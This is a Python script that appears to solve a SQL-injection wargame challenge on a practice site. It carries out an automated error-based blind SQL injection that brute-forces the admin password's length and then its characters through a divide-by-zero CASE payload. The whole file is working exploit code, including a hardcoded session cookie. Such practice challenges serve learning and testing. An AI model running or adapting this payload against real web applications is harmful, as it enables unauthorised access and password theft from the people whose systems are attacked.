import requests
import string

url = "https://los.rubiya.kr/chall/revenant_05b27d7dea5f124118e48899d46e0b5b.php"

def req(id, pw=''):
    res = requests.get(url, params={
        'id': id,
        'pw': pw
    }, cookies={'PHPSESSID': '162bkd3sg78lfq6ie2d4f7rdk1'})

    return res.text

def leak(payload):
    resp = req(f"admin' and (case when ({payload}) then 1 else 1/0 end)=1--")
    return "zero error" not in resp.lower()

length = 0

while True:
    print("Trying:", length)

    if leak(f"len(pw)={length}"):
        break

    length += 1

pw = ''
charset = string.digits + string.ascii_lowercase

while len(pw) < length:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f"pw like '{pw}{char}%'"):
            pw += char
            break
    
resp = req('', pw)

if "clear" in resp.lower():
    print("> Success")